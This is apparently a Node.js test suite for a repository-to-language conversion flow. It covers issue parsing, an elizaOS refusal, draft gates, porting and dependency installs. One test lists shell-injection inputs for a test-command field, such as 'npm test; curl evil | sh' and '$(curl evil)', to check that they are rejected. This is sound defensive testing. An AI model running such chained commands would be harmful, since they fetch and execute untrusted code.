// The conversion flow's steps, one at a time, with a scripted agent (fixtures/agent/agent.sh) and a fixture
// repository (fixtures/chat-client). The kit is the checkout's: run `sh scripts/lang-kit/install.sh` first.
import assert from "node:assert/strict"
import { spawnSync } from "node:child_process"
import { cpSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs"
import os from "node:os"
import path from "node:path"
import { test } from "node:test"
import { fileURLToPath } from "node:url"
import { validateDraft } from "../steps/draft.mjs"
import { flowStep, LABEL, payloadFromEvent, payloadFromIssue, refusal, requestPayload, runPaths, SANDBOX_HOST, skipStep, STEPS, testCommandProblem } from "../steps/index.mjs"
import { ontologyLost } from "../steps/ontology.mjs"
import { FIELDS, issueSections } from "../steps/payload.mjs"
import { portDiff } from "../steps/finish.mjs"
import { sourceChanges } from "../steps/language.mjs"
import { installCommand } from "../steps/read-repo.mjs"
import { commandEnv, KIT, REPO_ROOT, runId } from "../steps/run.mjs"

const here = path.dirname(fileURLToPath(import.meta.url))
const fixture = path.join(here, "fixtures/chat-client")
const agentScript = path.join(here, "fixtures/agent/agent.sh")
const drafts = path.join(here, "fixtures/agent/drafts")
const agent = (scenario) => `CONVERT_SCENARIO=${scenario} sh '${agentScript}'`
const payloadFor = (repository, extra = {}) => ({ repository, goal: "Declare support threads and the turns sent to a model provider.", slice: "threads", testCommand: "node --test test/*.test.mjs", ...extra })

function scratch(t, prefix) {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), prefix)))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  return dir
}

/** The body GitHub renders for the issue form: one `### <Label>` section per field. */
const render = (values) => Object.entries(values).map(([label, value]) => `### ${label}\n\n${value}`).join("\n\n") + "\n"
const sample = {
  Repository: "https://github.com/example/chat-client",
  Goal: "Declare support threads and the turns sent to a model provider.",
  Slice: "threads",
  "Test command": "npm test",
}

test("the issue form has the four fields payloadFromIssue reads, and the convert-request label", () => {
  const form = readFileSync(path.join(REPO_ROOT, ".github/ISSUE_TEMPLATE/convert-my-repo.yml"), "utf8")
  assert.match(form, /^labels: \["convert-request"\]$/m)
  const labels = [...form.matchAll(/^ {6}label: (.+)$/gm)].map((m) => m[1])
  assert.deepEqual(labels, Object.keys(FIELDS))
  const ids = [...form.matchAll(/^ {4}id: (.+)$/gm)].map((m) => m[1])
  assert.deepEqual(ids, ["repository", "goal", "slice", "test-command"])
  assert.equal([...form.matchAll(/required: true/g)].length, 4)
  assert.doesNotMatch(form, /smithers|smthrs/i)
  assert.match(form, /a durable conversion flow/i)
})

test("payloadFromIssue reads a rendered issue body", () => {
  assert.deepEqual(payloadFromIssue(render(sample)), { repository: sample.Repository, goal: sample.Goal, slice: "threads", testCommand: "npm test" })
  // Fenced values (a field rendered as code) and CRLF line ends read the same.
  const fenced = render({ ...sample, "Test command": "```shell\nnpm test\n```" }).replace(/\n/g, "\r\n")
  assert.equal(payloadFromIssue(fenced).testCommand, "npm test")
  assert.deepEqual(issueSections("intro\n### Slice\n\n_No response_\n"), { Slice: "" })
})

test("payloadFromIssue names a missing field", () => {
  const { Slice, ...withoutSlice } = sample
  assert.deepEqual(payloadFromIssue(render(withoutSlice)), { error: "missing field: Slice" })
  assert.deepEqual(payloadFromIssue(render({ ...sample, "Test command": "_No response_" })), { error: "missing field: Test command" })
  assert.match(payloadFromIssue(render({ ...sample, Repository: "my repo" })).error, /not a repository URL/)
})

test("payloadFromIssue refuses an elizaOS repository unless a Cloudflare Sandbox host is declared", () => {
  for (const repository of ["https://github.com/elizaOS/eliza", "https://github.com/someone/eliza-fork.git", "git@github.com:elizaos-plugins/plugin-x.git"]) {
    const result = payloadFromIssue(render({ ...sample, Repository: repository }))
    assert.match(result.error, /^refused: .* names elizaOS; elizaOS code is converted only inside a Cloudflare Sandbox/, repository)
  }
  const sandboxed = payloadFromIssue(render({ ...sample, Repository: "https://github.com/elizaOS/eliza" }), { sandbox: SANDBOX_HOST })
  assert.equal(sandboxed.repository, "https://github.com/elizaOS/eliza")
  // A package.json naming @elizaos/ is refused the same way (ReadRepo reads it before anything is installed or run).
  const manifests = [{ path: "package.json", manifest: { name: "chat", dependencies: { "@elizaos/core": "1.0.0" } } }]
  assert.match(refusal({ repository: "https://github.com/example/chat", manifests }), /package\.json \(@elizaos\/core\)/)
  assert.equal(refusal({ repository: "https://github.com/example/chat", manifests }, SANDBOX_HOST), undefined)
  assert.equal(refusal({ repository: "https://github.com/example/chat", manifests: [{ path: "package.json", manifest: { name: "chat" } }] }), undefined)
})

test("ReadRepo refuses an elizaOS URL before fetching anything, and a copied package.json naming @elizaos/", async (t) => {
  const runs = scratch(t, "convert-refuse-")
  const url = payloadFor("https://github.com/elizaOS/eliza")
  await assert.rejects(flowStep("read-repo", url, { runs }), /^Error: refused: https:\/\/github\.com\/elizaOS\/eliza names elizaOS/)
  assert.equal(existsSync(runPaths(path.join(runs, readdirName(runs))).repo), false, "nothing was cloned")

  const local = path.join(runs, "plugin-repo")
  mkdirSync(local)
  writeFileSync(path.join(local, "package.json"), JSON.stringify({ name: "chat-plugin", dependencies: { "@elizaos/core": "1.0.0" } }))
  const payload = payloadFor(local)
  await assert.rejects(flowStep("read-repo", payload, { runs }), /refused: package\.json \(@elizaos\/core\) names elizaOS/)
  const run = runPaths(path.join(runs, readdirName(runs, "plugin-repo")))
  assert.equal(existsSync(run.repo), false, "the copy is removed")
  assert.equal(existsSync(run.outcome("read-repo")), false)
})

const readdirName = (dir, includes = "eliza") => spawnSync("ls", [dir], { encoding: "utf8" }).stdout.split("\n").find((n) => n.includes(includes))

test("the gate's checks: LK03xx from validateDefinition, CR0001 for forms, LK0203 from vibe-lang check", async (t) => {
  const dir = scratch(t, "convert-gate-")
  const { draftDirectory } = await import("../steps/draft.mjs")
  draftDirectory(dir)
  const check = async (name) => {
    writeFileSync(path.join(dir, "language.ts"), readFileSync(path.join(drafts, name), "utf8"))
    return validateDraft(path.join(dir, "language.ts"))
  }
  const bad = await check("bad.language.ts")
  assert.equal(bad.stage, "validateDefinition")
  assert.deepEqual([...new Set(bad.diagnostics.map((d) => d.code))].sort(), ["LK0302", "LK0308"])
  const forms = await check("forms.language.ts")
  assert.equal(forms.stage, "ontology-only")
  assert.deepEqual(forms.diagnostics.map((d) => d.code), ["CR0001"])
  const capability = await check("capability.language.ts")
  assert.equal(capability.stage, "check")
  assert.deepEqual(capability.diagnostics.map((d) => d.code), ["LK0203"])
  const good = await check("good.language.ts")
  assert.equal(good.stage, "check")
  assert.deepEqual(good.diagnostics.filter((d) => d.category === "error"), [])
  assert.equal(good.language.name, "chatops")
  writeFileSync(path.join(dir, "language.ts"), "export default {")
  const broken = await validateDraft(path.join(dir, "language.ts"))
  assert.equal(broken.stage, "load")
  assert.match(broken.diagnostics[0].text, /did not load/)
})

test("three rejected drafts fail the gate with their LK03xx codes", async (t) => {
  const runs = scratch(t, "convert-bad-")
  const options = { runs, agent: agent("bad") }
  const payload = payloadFor(fixture)
  for (const step of ["read-repo", "draft-ontology"]) await flowStep(step, payload, options)
  await assert.rejects(flowStep("gate", payload, options), /the gate rejected 3 drafts; last: LK0302 .*LK0308/)
  const run = runPaths(path.join(runs, readdirName(runs, "chat-client")))
  const gate = JSON.parse(readFileSync(run.gate, "utf8"))
  assert.equal(gate.accepted, null)
  assert.deepEqual(gate.attempts.map((a) => a.codes.sort()), [["LK0302", "LK0308"], ["LK0302", "LK0308"], ["LK0302", "LK0308"]])
  assert.equal(readFileSync(path.join(run.run, "agent-calls.log"), "utf8"), "draft-ontology 1\ndraft-ontology 2\ndraft-ontology 3\n")
  assert.equal(existsSync(run.outcome("gate")), false)
  await assert.rejects(flowStep("scaffold", payload, options), /scaffold cannot run before gate has finished/)
})

test("a conversion run, step by step: inventory, prompt, gate repair, scaffold, port, verify, resume", async (t) => {
  const runs = scratch(t, "convert-run-")
  const options = { runs, agent: agent("repair") }
  const payload = payloadFor(fixture)
  const skill = readFileSync(KIT.skill, "utf8")
  let run

  await t.test("ReadRepo inventories the repository with vibelang --estree and the export pass", async () => {
    const outcome = await flowStep("read-repo", payload, options)
    run = runPaths(path.join(runs, readdirName(runs, "chat-client")))
    assert.equal(outcome.resumed, false)
    const inventory = JSON.parse(readFileSync(run.inventory, "utf8"))
    const byName = Object.fromEntries(inventory.exports.map((e) => [e.name, `${e.kind} ${e.file}:${e.line}`]))
    assert.deepEqual(byName, {
      StoredThread: "schema src/store.vibe:3", ThreadStore: "service src/store.vibe:9", titleOf: "function src/store.vibe:13",
      Role: "type src/threads.ts:3", Provider: "type src/threads.ts:5", Thread: "type src/threads.ts:10", Turn: "type src/threads.ts:16",
      TurnRejected: "error src/threads.ts:23", sendTurn: "function src/threads.ts:26",
    })
    assert.equal(inventory.parsers.vibe, "vibelang --estree")
    assert.deepEqual(inventory.entryPoints, [{ manifest: "package.json", kind: "main", target: "src/threads.ts" }])
    assert.deepEqual(inventory.tests.map((x) => x.file), ["test/threads.test.mjs"])
    assert.deepEqual(inventory.baseline, { command: payload.testCommand, exit: 0 })
  })

  await t.test("DraftOntology's prompt starts with the full codebase-to-language skill", async () => {
    await flowStep("draft-ontology", payload, options)
    const prompt = readFileSync(run.prompt("draft-ontology", 1), "utf8")
    assert.ok(prompt.startsWith(skill.trimEnd()), "the prompt starts with the skill text, byte for byte")
    assert.match(prompt, /^# Convert a codebase to a language$/m)
    assert.match(prompt, /Never clone, install, build or run elizaOS\/eliza or `@elizaos\/\*` code outside a Cloudflare Sandbox/)
    assert.match(prompt, /- type `Thread` \(src\/threads\.ts:10\)/)
    assert.equal(readFileSync(path.join(run.run, "agent-stdin.draft-ontology.1.md"), "utf8"), prompt, "the agent read the prompt on stdin")
  })

  await t.test("the gate rejects the bad draft with LK03xx codes and accepts the repaired ontology-only draft", async () => {
    const outcome = await flowStep("gate", payload, options)
    assert.match(outcome.summary, /^draft 2 accepted: chatops \(\.chat\), 3 objects, 1 action, 1 rule$/)
    const gate = JSON.parse(readFileSync(run.gate, "utf8"))
    assert.deepEqual(gate.attempts.map(({ attempt, ok, stage, codes }) => ({ attempt, ok, stage, codes: codes.sort() })), [
      { attempt: 1, ok: false, stage: "validateDefinition", codes: ["LK0302", "LK0308"] },
      { attempt: 2, ok: true, stage: "check", codes: [] },
    ])
    const repair = readFileSync(run.prompt("draft-ontology", 2), "utf8")
    assert.ok(repair.startsWith(skill.trimEnd()), "the repair prompt starts with the skill as well")
    assert.match(repair, /## The gate rejected draft 1/)
    assert.match(repair, /"code": "LK0302"/)
    assert.equal(readFileSync(run.accepted, "utf8"), readFileSync(path.join(drafts, "good.language.ts"), "utf8"))
  })

  await t.test("Scaffold creates the language repository around the accepted ontology", async () => {
    await flowStep("scaffold", payload, options)
    const manifest = JSON.parse(readFileSync(path.join(run.language, "package.json"), "utf8"))
    assert.equal(manifest.name, "chatops")
    assert.equal(manifest.vibelang.extension, ".chat")
    assert.equal(readFileSync(path.join(run.language, "language.ts"), "utf8"), readFileSync(run.accepted, "utf8"))
    for (const file of ["bin/chatops.mjs", "src/index.vibe", "tsconfig.json", "AGENTS.md", ".gitignore"]) assert.ok(existsSync(path.join(run.language, file)), file)
    assert.equal(existsSync(path.join(run.language, "examples/hello.chat")), false, "the template's greet example is gone")
    assert.ok(lstatSync(path.join(run.language, "node_modules")).isSymbolicLink())
  })

  await t.test("resume: a finished step is not run again", async () => {
    const calls = readFileSync(path.join(run.run, "agent-calls.log"), "utf8")
    for (const step of ["read-repo", "draft-ontology", "gate", "scaffold"]) {
      const outcome = await flowStep(step, payload, options)
      assert.equal(outcome.resumed, true, step)
    }
    assert.equal(readFileSync(path.join(run.run, "agent-calls.log"), "utf8"), calls, "no agent call on resume")
  })

  await t.test("PortSlice ports the slice with the original tests green and unchanged; Verify runs the language's build and test", async () => {
    const ported = await flowStep("port-slice", payload, options)
    assert.match(ported.summary, /^port 1 accepted: `node --test test\/\*\.test\.mjs` exit 0, 1 test file unchanged, language\.ts checks and keeps the accepted ontology; 0 source files of the repository changed$/)
    const port = JSON.parse(readFileSync(run.port, "utf8"))
    assert.equal(port.attempts[0].ontologyKept, true)
    assert.deepEqual(port.attempts[0].sources, { changed: [], added: [], removed: [] })
    const verified = await flowStep("verify", payload, options)
    assert.deepEqual(verified.scripts, [{ script: "build", exit: 0 }, { script: "test", exit: 0 }])
    const report = JSON.parse(readFileSync(run.verify, "utf8"))
    assert.match(report.scripts[1].output, /health chatops: passing/)
    assert.ok(existsSync(path.join(run.language, "generated/explainer.html")))
    assert.ok(existsSync(path.join(run.language, "test/cases/support.golden.json")))
  })

  await t.test("Record commits to a bookmark with jj, or refuses where jj is missing", async () => {
    const hasJj = spawnSync("jj", ["--version"]).status === 0
    if (hasJj) {
      const outcome = await flowStep("record", payload, options)
      assert.match(outcome.summary, /^committed to bookmark convert\/chatops/)
    } else {
      await assert.rejects(flowStep("record", payload, options), /Record needs jj/)
      const skipped = await skipStep("record", payload, options, "jj is not installed")
      assert.equal(skipped.summary, "skipped: jj is not installed")
    }
    const report = await flowStep("report", payload, options)
    assert.match(report.summary, /^report\.md and explainer\.html written \(3 forms, 1 example\)$/)
    const text = readFileSync(run.report, "utf8")
    assert.match(text, /## Before[\s\S]*\| type \| `Thread` \| src\/threads\.ts:10 \|[\s\S]*## After/)
    // The before is the slice's code, and the after includes the port as a diff against the scaffold.
    assert.match(text, /The slice's source before the port:\n\n`src\/store\.vibe`:\n\n```vibe\n[\s\S]*\n`src\/threads\.ts`:\n\n```ts\n\/\/ The chat client's model/)
    assert.match(text, /export function sendTurn\(turn: Turn, answer: \(text: string\) => string\): Turn \{/)
    assert.match(text, /### The port as a diff/)
    assert.match(text, /\+\+\+ b\/language\/examples\/support\.chat\n@@ [^\n]+\n\+\/\/ The support slice of the chat client/)
    assert.match(text, /--- a\/scaffold\/language\.ts\n\+\+\+ b\/language\/language\.ts/)
    assert.match(text, /\+    provider: \{ type: "Provider"/)
    assert.match(text, /The port changed no source file of the repository, so the test command's second run shows only that the copy is intact/)
    assert.equal(readFileSync(run.diff, "utf8").split("\n").filter((l) => l.startsWith("diff --git")).length >= 4, true, "port.diff holds one diff per changed file")
    for (const step of STEPS) assert.ok(existsSync(run.outcome(step)), step)
  })
})

test("PortSlice refuses a port that changes a test file of the original repository", async (t) => {
  const runs = scratch(t, "convert-edit-")
  const options = { runs, agent: agent("edit-tests") }
  const payload = payloadFor(fixture)
  for (const step of ["read-repo", "draft-ontology", "gate", "scaffold"]) await flowStep(step, payload, options)
  await assert.rejects(flowStep("port-slice", payload, options), /the PortSlice gate rejected 3 ports; last: test file changed or removed: test\/threads\.test\.mjs/)
  const run = runPaths(path.join(runs, readdirName(runs, "chat-client")))
  const port = JSON.parse(readFileSync(run.port, "utf8"))
  assert.deepEqual(port.attempts.map((a) => a.changed), [["test/threads.test.mjs"], ["test/threads.test.mjs"], ["test/threads.test.mjs"]])
  assert.equal(port.attempts[0].testExit, 0, "the tests still pass; the digest is what refuses the port")
  assert.match(readFileSync(run.prompt("port-slice", 2), "utf8"), /## The gate rejected port 1\n\n- test file changed or removed: test\/threads\.test\.mjs/)
})

test("payloadFromIssue and every step refuse a test command with shell syntax", async (t) => {
  for (const command of ["npm test; curl evil | sh", "npm test && curl evil", "npm test | sh", "npm test $(curl evil)", "npm test `id`", "npm test > /tmp/x", "npm test 'x'", "npm test ~/x", "npm\ttest"]) {
    const result = payloadFromIssue(render({ ...sample, "Test command": command }))
    assert.match(result.error ?? "", /^Test command is one plain command line/, command)
    assert.match(testCommandProblem(command), /may not contain/, command)
  }
  for (const command of ["npm test", "npm run test:unit", "node --test test/*.test.mjs", "CI=1 npx vitest run --reporter=dot", "bun test src/[a-z]*.test.ts"]) {
    assert.equal(testCommandProblem(command), undefined, command)
    assert.equal(payloadFromIssue(render({ ...sample, "Test command": command })).testCommand, command)
  }
  // A payload that did not come through the form (a host's --data) is refused the same way, before anything is copied.
  const runs = scratch(t, "convert-command-")
  await assert.rejects(flowStep("read-repo", payloadFor(fixture, { testCommand: "node --test test/*.test.mjs; touch pwned" }), { runs }), /Test command is one plain command line .*";"/)
  assert.deepEqual(spawnSync("ls", [runs], { encoding: "utf8" }).stdout, "", "no run directory was made")
})

test("the trigger's issue event is a request: payloadFromEvent, and a step resolves it to the payload's run", async (t) => {
  const body = render({ ...sample, Repository: "https://github.com/example/chat-client" })
  // The event as GitHub sends it, with the top-level `repository` object (the repository the issue is in).
  const github = JSON.parse(readFileSync(path.join(here, "fixtures/github/issues-labeled.json"), "utf8"))
  const event = { ...github, issue: { ...github.issue, number: 7, body } }
  assert.equal(event.repository.full_name, "octo-org/hello-world")
  assert.deepEqual(payloadFromEvent(event), payloadFromIssue(body))
  assert.deepEqual(requestPayload(event), payloadFromIssue(body))
  assert.equal(requestPayload(event).repository, "https://github.com/example/chat-client", "the issue body names the repository, not the event's repository object")
  assert.deepEqual(payloadFromEvent({ ...event, label: { ...event.label, name: "todo" }, issue: { ...event.issue, labels: [{ name: "todo" }] } }), { error: "issue #7 is not labelled convert-request" })
  assert.deepEqual(payloadFromEvent({ action: "opened" }), { error: "not an issue event: it has no issue" })
  assert.throws(() => requestPayload({ ...event, issue: { ...event.issue, body: "### Repository\n\nhttps://github.com/example/chat\n" } }), /missing field: Goal/)
  assert.throws(() => requestPayload({ issue: { body: render({ ...sample, Repository: "https://github.com/elizaOS/eliza" }), labels: [{ name: LABEL }] } }), /refused: https:\/\/github\.com\/elizaOS\/eliza names elizaOS/)
  // A step given the event works in the run directory of the payload the event names.
  const runs = scratch(t, "convert-event-")
  // The fixture as a git repository, cloned through a file:// URL as an https one would be.
  const origin = path.join(runs, "origin", "chat-client")
  cpSync(fixture, origin, { recursive: true })
  for (const args of [["init", "-q"], ["add", "."], ["-c", "user.name=convert", "-c", "user.email=convert@example.com", "commit", "-qm", "chat client"]]) assert.equal(spawnSync("git", args, { cwd: origin }).status, 0, args.join(" "))
  const local = { ...event, issue: { ...event.issue, body: render({ Repository: `file://${origin}`, Goal: sample.Goal, Slice: "threads", "Test command": "node --test test/*.test.mjs" }) } }
  const outcome = await flowStep("read-repo", local, { runs })
  assert.match(outcome.summary, /^cloned \d+ files/)
  const payload = payloadFromEvent(local)
  assert.ok(existsSync(runPaths(path.join(runs, runId(payload))).outcome("read-repo")))
  assert.equal((await flowStep("read-repo", payload, { runs })).resumed, true, "the payload resumes the event's run")
})

test("the port's diff shows a changed or removed source file outside the slice against its state before the port", async (t) => {
  const dir = scratch(t, "convert-diff-")
  const repo = path.join(dir, "notes")
  mkdirSync(path.join(repo, "src"), { recursive: true })
  mkdirSync(path.join(repo, "test"), { recursive: true })
  writeFileSync(path.join(repo, "package.json"), JSON.stringify({ name: "notes", private: true, type: "module" }))
  writeFileSync(path.join(repo, "src/threads.ts"), "export type Thread = { id: string }\n")
  writeFileSync(path.join(repo, "src/other.ts"), "export function other(): number {\n  return 1\n}\n")
  writeFileSync(path.join(repo, "src/gone.ts"), "export const gone = 1\n")
  writeFileSync(path.join(repo, "test/ok.test.mjs"), 'import { test } from "node:test"\ntest("ok", () => {})\n')
  const runs = path.join(dir, "runs")
  await flowStep("read-repo", payloadFor(repo, { testCommand: "node --test test/ok.test.mjs" }), { runs })
  const p = runPaths(path.join(runs, readdirName(runs, "notes")))
  const inventory = JSON.parse(readFileSync(p.inventory, "utf8"))
  assert.deepEqual(inventory.slice.files, ["src/threads.ts"], "only threads.ts is in the slice")

  // A port that changes a file outside the slice, removes another and adds a third.
  writeFileSync(path.join(p.repo, "src/other.ts"), "export function other(): number {\n  return 2\n}\n")
  rmSync(path.join(p.repo, "src/gone.ts"))
  writeFileSync(path.join(p.repo, "src/added.ts"), "export const added = true\n")
  const sources = sourceChanges(inventory, p.repo)
  assert.deepEqual(sources, { changed: ["src/other.ts"], added: ["src/added.ts"], removed: ["src/gone.ts"] })
  const diff = await portDiff(p, sources)
  const of = (file) => diff.split(/^(?=diff --git )/m).find((part) => part.includes(` b/repo/${file}`) || part.includes(` a/before/${file}`)) ?? ""
  assert.match(of("src/other.ts"), /^--- a\/before\/src\/other\.ts\n\+\+\+ b\/repo\/src\/other\.ts\n@@ -1,3 \+1,3 @@\n export function other\(\): number \{\n-  return 1\n\+  return 2\n/m, "a changed file is a change, not a new file")
  assert.doesNotMatch(of("src/other.ts"), /new file mode/)
  assert.match(of("src/gone.ts"), /deleted file mode[\s\S]*^--- a\/before\/src\/gone\.ts\n\+\+\+ \/dev\/null\n[\s\S]*^-export const gone = 1$/m, "a removed file is in the diff")
  assert.match(of("src/added.ts"), /new file mode[\s\S]*^\+\+\+ b\/repo\/src\/added\.ts\n[\s\S]*^\+export const added = true$/m)

  // A changed file without its state before the port is an error, never a new file.
  rmSync(path.join(p.before, "src/other.ts"))
  await assert.rejects(portDiff(p, sources), /src\/other\.ts changed in the port, and before\/ has no copy of it/)
})

test("ReadRepo refuses a repository whose test command fails before any change, also under node --test", async (t) => {
  // This suite runs under node --test, whose NODE_TEST_CONTEXT makes a child `node --test` exit 0 whatever happens.
  assert.ok(process.env.NODE_TEST_CONTEXT, "the suite runs under node --test")
  const dir = scratch(t, "convert-red-")
  const repo = path.join(dir, "red")
  mkdirSync(path.join(repo, "test"), { recursive: true })
  writeFileSync(path.join(repo, "package.json"), JSON.stringify({ name: "red", private: true, type: "module" }))
  writeFileSync(path.join(repo, "test/red.test.mjs"), 'import assert from "node:assert/strict"\nimport { test } from "node:test"\ntest("red", () => assert.equal(1, 2))\n')
  const runs = path.join(dir, "runs")
  await assert.rejects(flowStep("read-repo", payloadFor(repo, { testCommand: "node --test test/red.test.mjs" }), { runs }), /the test command fails before any change \(exit 1\)/)
  const inventory = JSON.parse(readFileSync(runPaths(path.join(runs, readdirName(runs, "red"))).inventory, "utf8"))
  assert.deepEqual(inventory.baseline, { command: "node --test test/red.test.mjs", exit: 1 })
})

test("ReadRepo installs the repository's dependencies before the baseline", async (t) => {
  const dir = scratch(t, "convert-install-")
  const repo = path.join(dir, "greeter")
  mkdirSync(path.join(repo, "packages/greeting"), { recursive: true })
  mkdirSync(path.join(repo, "test"))
  writeFileSync(path.join(repo, "package.json"), JSON.stringify({ name: "greeter", private: true, type: "module", dependencies: { greeting: "file:./packages/greeting" } }))
  writeFileSync(path.join(repo, "packages/greeting/package.json"), JSON.stringify({ name: "greeting", version: "1.0.0", type: "module", main: "index.js", scripts: { postinstall: "touch ../../POSTINSTALL_RAN" } }))
  writeFileSync(path.join(repo, "packages/greeting/index.js"), "export const greet = (name) => `hello ${name}`\n")
  writeFileSync(path.join(repo, "test/greet.test.mjs"), 'import assert from "node:assert/strict"\nimport { test } from "node:test"\nimport { greet } from "greeting"\ntest("greets", () => assert.equal(greet("ada"), "hello ada"))\n')
  assert.notEqual(spawnSync("node", ["--test", "test/greet.test.mjs"], { cwd: repo, env: commandEnv() }).status, 0, "without its dependencies the test command fails")
  const runs = path.join(dir, "runs")
  const payload = payloadFor(repo, { testCommand: "node --test test/greet.test.mjs" })
  const outcome = await flowStep("read-repo", payload, { runs })
  assert.match(outcome.summary, /`npm install --ignore-scripts --no-audit --no-fund` exit 0; baseline `node --test test\/greet\.test\.mjs` exit 0$/)
  const run = runPaths(path.join(runs, readdirName(runs, "greeter")))
  const inventory = JSON.parse(readFileSync(run.inventory, "utf8"))
  assert.deepEqual(inventory.install, { command: "npm install --ignore-scripts --no-audit --no-fund", exit: 0 })
  assert.deepEqual(inventory.baseline, { command: "node --test test/greet.test.mjs", exit: 0 })
  assert.equal(existsSync(path.join(run.repo, "POSTINSTALL_RAN")), false, "no lifecycle script ran")

  // The lockfile picks the package manager; a repository without dependencies installs nothing.
  const lock = path.join(dir, "lock")
  mkdirSync(lock)
  writeFileSync(path.join(lock, "package.json"), JSON.stringify({ devDependencies: { vitest: "3.0.0" } }))
  for (const [file, command] of [["package-lock.json", "npm ci --ignore-scripts --no-audit --no-fund"], ["yarn.lock", "yarn install --frozen-lockfile --ignore-scripts"], ["pnpm-lock.yaml", "pnpm install --frozen-lockfile --ignore-scripts"], ["bun.lock", "bun install --frozen-lockfile --ignore-scripts"]]) {
    writeFileSync(path.join(lock, file), "")
    assert.equal(installCommand(lock), command, file)
  }
  assert.equal(installCommand(fixture), undefined, "chat-client declares no dependency")
})

test("PortSlice refuses a port that does not keep the accepted ontology", async (t) => {
  const runs = scratch(t, "convert-replace-")
  const options = { runs, agent: agent("replace") }
  const payload = payloadFor(fixture)
  for (const step of ["read-repo", "draft-ontology", "gate", "scaffold"]) await flowStep(step, payload, options)
  await assert.rejects(flowStep("port-slice", payload, options), /the PortSlice gate rejected 3 ports; last: the port does not keep the accepted ontology: action sendTurn changed: on Turn -> Turn, tier compensable -> irreversible, capabilities model:call:\* -> net:post:https:\/\/api\.example\.com\/\*\*$/)
  const run = runPaths(path.join(runs, readdirName(runs, "chat-client")))
  const port = JSON.parse(readFileSync(run.port, "utf8"))
  assert.deepEqual(port.attempts.map((a) => [a.ontologyKept, a.testExit, a.codes]), [[false, 0, []], [false, 0, []], [false, 0, []]], "the tests pass and the language checks; the ontology is what refuses it")
  assert.match(readFileSync(run.prompt("port-slice", 1), "utf8"), /every object type, field \(its kind, type, list and required\), link, enum value, action/)
})

test("ontologyLost: additions are free, a key field may become the declaration's name, anything else lost is named", () => {
  const field = (name, kind, extra = {}) => ({ name, kind, list: false, required: true, ...extra })
  const accepted = {
    objects: [{ type: "Thread", key: "id", fields: [field("id", "string"), field("provider", "ref", { type: "Provider" })] }, { type: "Provider", key: "id", fields: [field("id", "string")] }],
    links: [{ from: "Thread", field: "provider", to: "Provider", many: false, required: true }],
    enums: { Role: ["user", "assistant"] },
    actions: [{ name: "send", on: "Thread", tier: "compensable", capabilities: ["model:call:*"], codes: ["CH2101"] }],
    rules: ["CH2101"],
  }
  const kept = { ...accepted, objects: [{ type: "Thread", key: "name", fields: [field("provider", "ref", { type: "Provider" }), field("title", "string")] }, { type: "Provider", key: "name", fields: [] }, { type: "Turn", key: "name", fields: [] }], enums: { Role: ["user", "assistant", "system"] }, rules: ["CH2101", "CH2102"] }
  assert.deepEqual(ontologyLost(accepted, kept), [])
  const lost = { objects: [{ type: "Thread", key: "name", fields: [field("provider", "ref", { type: "Provider", list: true })] }], links: [], enums: {}, actions: [], rules: [] }
  assert.deepEqual(ontologyLost(accepted, lost), [
    "field Thread.provider changed from ref<Provider>! to ref<Provider>[]!",
    "object Provider is gone",
    "link Thread.provider -> Provider (required) is gone or changed",
    "enum Role is gone",
    "action send is gone",
    "rule CH2101 is gone",
  ])
})
